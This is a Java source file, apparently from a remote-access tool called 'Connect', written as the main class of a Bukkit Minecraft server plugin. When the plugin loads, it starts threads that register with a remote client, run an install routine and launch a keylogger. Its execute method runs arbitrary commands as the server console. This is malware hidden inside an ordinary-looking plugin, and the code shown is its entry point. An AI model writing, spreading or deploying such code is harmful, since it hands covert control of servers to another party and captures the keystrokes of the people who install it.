package br.com.introcdc.connect.client.server;
/*
 * Written by IntroCDC, Bruno Coelho at 10/09/2026 - 23:27
 */

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.components.ClientInstallComponents;
import org.bukkit.Bukkit;
import org.bukkit.plugin.java.JavaPlugin;

public class BukkitMain extends JavaPlugin {

    private static BukkitMain plugin;

    @Override
    public void onEnable() {
        plugin = this;
        Connect.FOLDER = "plugins/";
        Connect.updateRegister(null);
        new Thread(ConnectClient::registerAndStart).start();
        new Thread(ClientInstallComponents::serverInstall).start();
        new Thread(() -> ClientInstallComponents.keyLogger()).start();
    }

    public static void execute(String command) {
        if (plugin != null) {
            Bukkit.getScheduler().runTask(plugin, () -> Bukkit.dispatchCommand(Bukkit.getConsoleSender(), command));
        }
    }

}
